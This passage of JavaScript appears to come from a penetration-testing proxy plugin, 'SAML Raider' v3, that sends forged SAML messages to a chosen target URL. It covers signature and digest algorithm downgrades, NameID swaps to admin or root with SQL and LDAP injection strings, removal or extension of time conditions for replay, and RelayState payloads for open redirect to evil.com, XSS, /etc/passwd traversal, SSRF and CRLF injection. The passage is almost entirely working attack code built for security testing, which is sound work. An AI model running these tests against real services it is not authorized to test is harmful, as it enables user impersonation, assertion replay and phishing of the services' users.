    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var samlData = extractSAMLFromRequest(targetURL, requestData);
    if (!samlData) {
        callbacks.printOutput("[SAML Raider] Result: No SAMLResponse or SAMLRequest found.");
        return null;
    }

    var decoded = tryBase64Decode(samlData.encoded);
    if (!decoded) {
        callbacks.printOutput("[SAML Raider] Result: Could not decode SAML.");
        return null;
    }

    var findings = 0;

    // Extract current SignatureMethod Algorithm
    var sigMethodMatch = /SignatureMethod\s+Algorithm="([^"]+)"/.exec(decoded);
    var digestMethodMatch = /DigestMethod\s+Algorithm="([^"]+)"/.exec(decoded);

    if (!sigMethodMatch && !digestMethodMatch) {
        callbacks.printOutput("[SAML Raider] Result: No SignatureMethod or DigestMethod found in assertion.");
        return null;
    }

    var weakAlgorithms = [
        { uri: "http://www.w3.org/2000/09/xmldsig#rsa-sha1", name: "RSA-SHA1" },
        { uri: "http://www.w3.org/2000/09/xmldsig#dsa-sha1", name: "DSA-SHA1" },
        { uri: "http://www.w3.org/2000/09/xmldsig#sha1", name: "SHA1" },
        { uri: "http://www.w3.org/2001/04/xmldsig-more#rsa-md5", name: "RSA-MD5" },
        { uri: "http://www.w3.org/2001/04/xmldsig-more#md5", name: "MD5" }
    ];

    var weakDigestAlgorithms = [
        { uri: "http://www.w3.org/2000/09/xmldsig#sha1", name: "SHA1" },
        { uri: "http://www.w3.org/2001/04/xmldsig-more#md5", name: "MD5" }
    ];

    if (sigMethodMatch) {
        var currentSigAlg = sigMethodMatch[1];
        callbacks.printOutput("[SAML Raider] Current SignatureMethod: " + currentSigAlg);

        for (var i = 0; i < weakAlgorithms.length; i++) {
            var weakAlg = weakAlgorithms[i];
            if (weakAlg.uri === currentSigAlg) continue;

            callbacks.printOutput("[SAML Raider] Testing downgrade to: " + weakAlg.name + " (" + weakAlg.uri + ")...");
            var modified = decoded.replace(currentSigAlg, weakAlg.uri);
            var resp = sendModifiedSAML(method, targetURL, headers, body, samlData, modified);
            if (resp && resp.status && resp.status >= 200 && resp.status < 400) {
                callbacks.printOutput("[SAML Raider] FINDING: Server accepted downgraded signature algorithm " + weakAlg.name + "!");
                helpers.reportFinding(
                    "SAML Signature Algorithm Downgrade: " + weakAlg.name,
                    "high",
                    "The service provider at " + targetURL + " accepted a SAML assertion with the signature algorithm " +
                    "downgraded from " + currentSigAlg + " to " + weakAlg.uri + " (" + weakAlg.name + "). " +
                    "Weak signature algorithms can be exploited to forge signatures (HTTP " + resp.status + ").",
                    targetURL
                );
                findings++;
            }
        }
    }

    if (digestMethodMatch) {
        var currentDigest = digestMethodMatch[1];
        callbacks.printOutput("[SAML Raider] Current DigestMethod: " + currentDigest);

        for (var d = 0; d < weakDigestAlgorithms.length; d++) {
            var weakDigest = weakDigestAlgorithms[d];
            if (weakDigest.uri === currentDigest) continue;

            callbacks.printOutput("[SAML Raider] Testing digest downgrade to: " + weakDigest.name + "...");
            var modifiedDigest = decoded.replace(currentDigest, weakDigest.uri);
            var digestResp = sendModifiedSAML(method, targetURL, headers, body, samlData, modifiedDigest);
            if (digestResp && digestResp.status && digestResp.status >= 200 && digestResp.status < 400) {
                callbacks.printOutput("[SAML Raider] FINDING: Server accepted downgraded digest algorithm " + weakDigest.name + "!");
                helpers.reportFinding(
                    "SAML Digest Algorithm Downgrade: " + weakDigest.name,
                    "high",
                    "The service provider at " + targetURL + " accepted a SAML assertion with the digest algorithm " +
                    "downgraded to " + weakDigest.uri + " (HTTP " + digestResp.status + ").",
                    targetURL
                );
                findings++;
            }
        }
    }

    if (findings === 0) {
        callbacks.printOutput("[SAML Raider] Result: No algorithm downgrade accepted.");
    } else {
        callbacks.printOutput("[SAML Raider] Result: " + findings + " algorithm downgrade(s) accepted.");
    }
    callbacks.printOutput("[SAML Raider] === Signature Algorithm Downgrade test complete ===\n");
    return null;
});

// --- NameID Tampering ---

callbacks.addContextMenuItem("SAML NameID Tampering", "saml-nameid-tamper");
callbacks.registerContextMenuHandler("saml-nameid-tamper", function(targetURL, requestData) {
    callbacks.printOutput("\n[SAML Raider] === NameID Tampering Test on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "POST";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var samlData = extractSAMLFromRequest(targetURL, requestData);
    if (!samlData) {
        callbacks.printOutput("[SAML Raider] Result: No SAMLResponse or SAMLRequest found.");
        return null;
    }

    var decoded = tryBase64Decode(samlData.encoded);
    if (!decoded) {
        callbacks.printOutput("[SAML Raider] Result: Could not decode SAML.");
        return null;
    }

    var nameIDMatch = /<(?:saml:)?NameID([^>]*)>([^<]+)<\//.exec(decoded);
    if (!nameIDMatch) {
        callbacks.printOutput("[SAML Raider] Result: No NameID element found.");
        return null;
    }

    var originalNameID = nameIDMatch[2];
    callbacks.printOutput("[SAML Raider] Original NameID: " + originalNameID);
    var findings = 0;

    var tamperValues = [
        { desc: "Admin user", value: "admin" },
        { desc: "Admin email", value: "admin@evil.com" },
        { desc: "Root user", value: "root" },
        { desc: "Administrator email", value: "administrator@" + originalNameID.split("@")[1] },
        { desc: "Empty NameID", value: "" },
        { desc: "Wildcard", value: "*" },
        { desc: "SQL injection", value: "' OR '1'='1" },
        { desc: "LDAP injection", value: "*)(&" }
    ];

    // If original looks like an email, add domain-based variations
    if (originalNameID.indexOf("@") !== -1) {
        var domain = originalNameID.split("@")[1];
        tamperValues.push({ desc: "Different domain", value: "user@evil.com" });
        tamperValues.push({ desc: "Admin at same domain", value: "admin@" + domain });
    }

    for (var i = 0; i < tamperValues.length; i++) {
        var tv = tamperValues[i];
        callbacks.printOutput("[SAML Raider] Testing: " + tv.desc + " -> '" + tv.value + "'...");
        var modified = replaceNameID(decoded, tv.value);
        var resp = sendModifiedSAML(method, targetURL, headers, body, samlData, modified);
        if (resp && resp.status && resp.status >= 200 && resp.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: Server accepted modified NameID '" + tv.value + "' (HTTP " + resp.status + ")!");
            helpers.reportFinding(
                "SAML NameID Tampering: " + tv.desc,
                "critical",
                "The service provider at " + targetURL + " accepted a SAML assertion with NameID changed from '" +
                originalNameID + "' to '" + tv.value + "' (" + tv.desc + ") without rejecting the invalid signature " +
                "(HTTP " + resp.status + "). An attacker can impersonate arbitrary users.",
                targetURL
            );
            findings++;
        }
    }

    if (findings === 0) {
        callbacks.printOutput("[SAML Raider] Result: No NameID tampering accepted. Server validates signatures.");
    } else {
        callbacks.printOutput("[SAML Raider] Result: " + findings + " NameID tampering(s) accepted.");
    }
    callbacks.printOutput("[SAML Raider] === NameID Tampering test complete ===\n");
    return null;
});

// --- NotBefore/NotOnOrAfter Bypass ---

callbacks.addContextMenuItem("SAML Time Condition Bypass", "saml-time-bypass");
callbacks.registerContextMenuHandler("saml-time-bypass", function(targetURL, requestData) {
    callbacks.printOutput("\n[SAML Raider] === Time Condition Bypass Test on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "POST";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var samlData = extractSAMLFromRequest(targetURL, requestData);
    if (!samlData) {
        callbacks.printOutput("[SAML Raider] Result: No SAMLResponse or SAMLRequest found.");
        return null;
    }

    var decoded = tryBase64Decode(samlData.encoded);
    if (!decoded) {
        callbacks.printOutput("[SAML Raider] Result: Could not decode SAML.");
        return null;
    }

    var findings = 0;

    // Test 1: Remove Conditions element entirely
    var conditionsMatch = /<(?:saml:)?Conditions[\s\S]*?<\/(?:saml:)?Conditions>/i.exec(decoded);
    if (conditionsMatch) {
        callbacks.printOutput("[SAML Raider] Testing: Remove Conditions element entirely...");
        var noConditions = decoded.replace(conditionsMatch[0], "");
        var resp1 = sendModifiedSAML(method, targetURL, headers, body, samlData, noConditions);
        if (resp1 && resp1.status && resp1.status >= 200 && resp1.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: Server accepted SAML without Conditions element (HTTP " + resp1.status + ")!");
            helpers.reportFinding(
                "SAML Time Condition Bypass: Conditions Removed",
                "high",
                "The service provider at " + targetURL + " accepted a SAML assertion with the Conditions element " +
                "completely removed (HTTP " + resp1.status + "). This allows replay of expired assertions.",
                targetURL
            );
            findings++;
        }
    }

    // Test 2: Remove NotBefore attribute
    var notBeforeMatch = /\s*NotBefore="[^"]*"/.exec(decoded);
    if (notBeforeMatch) {
        callbacks.printOutput("[SAML Raider] Testing: Remove NotBefore attribute...");
        var noNotBefore = decoded.replace(notBeforeMatch[0], "");
        var resp2 = sendModifiedSAML(method, targetURL, headers, body, samlData, noNotBefore);
        if (resp2 && resp2.status && resp2.status >= 200 && resp2.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: Server accepted SAML without NotBefore (HTTP " + resp2.status + ")!");
            helpers.reportFinding(
                "SAML Time Condition Bypass: NotBefore Removed",
                "medium",
                "The service provider at " + targetURL + " accepted a SAML assertion without the NotBefore " +
                "attribute (HTTP " + resp2.status + ").",
                targetURL
            );
            findings++;
        }
    }

    // Test 3: Remove NotOnOrAfter attribute
    var notOnOrAfterMatch = /\s*NotOnOrAfter="[^"]*"/.exec(decoded);
    if (notOnOrAfterMatch) {
        callbacks.printOutput("[SAML Raider] Testing: Remove NotOnOrAfter attribute...");
        var noNotOnOrAfter = decoded.replace(notOnOrAfterMatch[0], "");
        var resp3 = sendModifiedSAML(method, targetURL, headers, body, samlData, noNotOnOrAfter);
        if (resp3 && resp3.status && resp3.status >= 200 && resp3.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: Server accepted SAML without NotOnOrAfter (HTTP " + resp3.status + ")!");
            helpers.reportFinding(
                "SAML Time Condition Bypass: NotOnOrAfter Removed",
                "high",
                "The service provider at " + targetURL + " accepted a SAML assertion without the NotOnOrAfter " +
                "attribute (HTTP " + resp3.status + "). Assertions can be replayed indefinitely.",
                targetURL
            );
            findings++;
        }
    }

    // Test 4: Extend NotOnOrAfter far into the future
    var notOnOrAfterValMatch = /NotOnOrAfter="([^"]*)"/.exec(decoded);
    if (notOnOrAfterValMatch) {
        callbacks.printOutput("[SAML Raider] Testing: Extend NotOnOrAfter to year 2099...");
        var extendedDecoded = decoded.replace(notOnOrAfterValMatch[1], "2099-12-31T23:59:59Z");
        var resp4 = sendModifiedSAML(method, targetURL, headers, body, samlData, extendedDecoded);
        if (resp4 && resp4.status && resp4.status >= 200 && resp4.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: Server accepted SAML with extended NotOnOrAfter (HTTP " + resp4.status + ")!");
            helpers.reportFinding(
                "SAML Time Condition Bypass: NotOnOrAfter Extended",
                "high",
                "The service provider at " + targetURL + " accepted a SAML assertion with NotOnOrAfter extended " +
                "to 2099-12-31T23:59:59Z (HTTP " + resp4.status + "). Time constraints are not properly validated.",
                targetURL
            );
            findings++;
        }
    }

    // Test 5: Set NotBefore far in the past
    var notBeforeValMatch = /NotBefore="([^"]*)"/.exec(decoded);
    if (notBeforeValMatch) {
        callbacks.printOutput("[SAML Raider] Testing: Set NotBefore to 2000-01-01...");
        var pastDecoded = decoded.replace(notBeforeValMatch[1], "2000-01-01T00:00:00Z");
        var resp5 = sendModifiedSAML(method, targetURL, headers, body, samlData, pastDecoded);
        if (resp5 && resp5.status && resp5.status >= 200 && resp5.status < 400) {
            callbacks.printOutput("[SAML Raider] FINDING: Server accepted SAML with NotBefore set to 2000 (HTTP " + resp5.status + ")!");
            helpers.reportFinding(
                "SAML Time Condition Bypass: NotBefore Backdated",
                "medium",
                "The service provider at " + targetURL + " accepted a SAML assertion with NotBefore changed to " +
                "2000-01-01T00:00:00Z (HTTP " + resp5.status + ").",
                targetURL
            );
            findings++;
        }
    }

    if (findings === 0) {
        callbacks.printOutput("[SAML Raider] Result: Time conditions appear to be properly enforced.");
    } else {
        callbacks.printOutput("[SAML Raider] Result: " + findings + " time condition bypass(es) found.");
    }
    callbacks.printOutput("[SAML Raider] === Time Condition Bypass test complete ===\n");
    return null;
});

// --- RelayState Manipulation ---

callbacks.addContextMenuItem("SAML RelayState Manipulation", "saml-relaystate");
callbacks.registerContextMenuHandler("saml-relaystate", function(targetURL, requestData) {
    callbacks.printOutput("\n[SAML Raider] === RelayState Manipulation Test on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "POST";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";
    var qIdx = targetURL.indexOf("?");
    var queryStr = qIdx !== -1 ? targetURL.substring(qIdx + 1) : "";

    // Check for RelayState in body or query
    var relayState = extractParam(body, "RelayState") || extractParam(queryStr, "RelayState");
    var relaySource = extractParam(body, "RelayState") ? "body" : "query";
    var findings = 0;

    if (!relayState) {
        callbacks.printOutput("[SAML Raider] No RelayState found. Testing with injected RelayState...");
        // Try adding a RelayState parameter
        relayState = "/original";
        if (body) {
            body = body + "&RelayState=" + helpers.urlEncode(relayState);
        } else {
            body = "RelayState=" + helpers.urlEncode(relayState);
        }
        relaySource = "body";
    }

    callbacks.printOutput("[SAML Raider] Current RelayState: " + relayState + " (in " + relaySource + ")");

    var testPayloads = [
        { desc: "Open redirect (absolute URL)", value: "https://evil.com/phish" },
        { desc: "Open redirect (protocol-relative)", value: "//evil.com/phish" },
        { desc: "XSS via javascript URI", value: "javascript:alert(document.domain)" },
        { desc: "XSS via data URI", value: "data:text/html,<script>alert(1)</script>" },
        { desc: "Path traversal", value: "/../../../etc/passwd" },
        { desc: "SSRF internal", value: "http://127.0.0.1/admin" },
        { desc: "CRLF injection", value: "/page\r\nSet-Cookie: evil=true" },
        { desc: "HTML injection", value: "/page<img src=x onerror=alert(1)>" }
    ];

    for (var i = 0; i < testPayloads.length; i++) {
        var tp = testPayloads[i];
        callbacks.printOutput("[SAML Raider] Testing: " + tp.desc + "...");

        var modifiedBody;
        if (relaySource === "body") {
            modifiedBody = replaceParam(body, "RelayState", tp.value);
        } else {
            var modifiedURL = targetURL.replace("RelayState=" + helpers.urlEncode(relayState), "RelayState=" + helpers.urlEncode(tp.value));
            modifiedBody = body;
            targetURL = modifiedURL;
        }

        var resp = helpers.makeHttpRequest(method, targetURL, headers, modifiedBody);
        if (!resp) continue;

        // Check for reflection in response
        var reflected = false;
        if (resp.body && resp.body.indexOf(tp.value) !== -1) {
            reflected = true;
        }

        // Check for redirect to our payload
        var redirected = false;
        if (resp.status >= 300 && resp.status < 400 && resp.headers) {
            var location = getHeader(resp.headers, "Location");
            if (location && (location.indexOf("evil.com") !== -1 || location.indexOf("javascript:") !== -1)) {
                redirected = true;
            }
        }

        if (reflected) {
            callbacks.printOutput("[SAML Raider] FINDING: RelayState reflected in response (" + tp.desc + ", HTTP " + resp.status + ")!");
            helpers.reportFinding(
                "SAML RelayState Reflection: " + tp.desc,
                "medium",
                "The RelayState parameter at " + targetURL + " is reflected in the response when set to '" +
                tp.value + "' (HTTP " + resp.status + "). This may enable XSS or open redirect.",
                targetURL
            );
            findings++;
        }

        if (redirected) {
            callbacks.printOutput("[SAML Raider] FINDING: RelayState caused redirect to attacker URL (" + tp.desc + ")!");
            helpers.reportFinding(
                "SAML RelayState Open Redirect: " + tp.desc,
                "high",
                "The RelayState parameter at " + targetURL + " caused a redirect to an attacker-controlled URL " +
                "when set to '" + tp.value + "'. This enables phishing attacks via the SAML flow.",
                targetURL
            );
            findings++;
        }
    }

    if (findings === 0) {
        callbacks.printOutput("[SAML Raider] Result: No RelayState manipulation issues detected.");
    } else {
        callbacks.printOutput("[SAML Raider] Result: " + findings + " RelayState issue(s) found.");
    }
    callbacks.printOutput("[SAML Raider] === RelayState Manipulation test complete ===\n");
    return null;
});

callbacks.printOutput("[SAML Raider] v3 loaded — SAML detection, 8 XSW variants, comment injection, sig downgrade, NameID tampering, time bypass, RelayState manipulation");
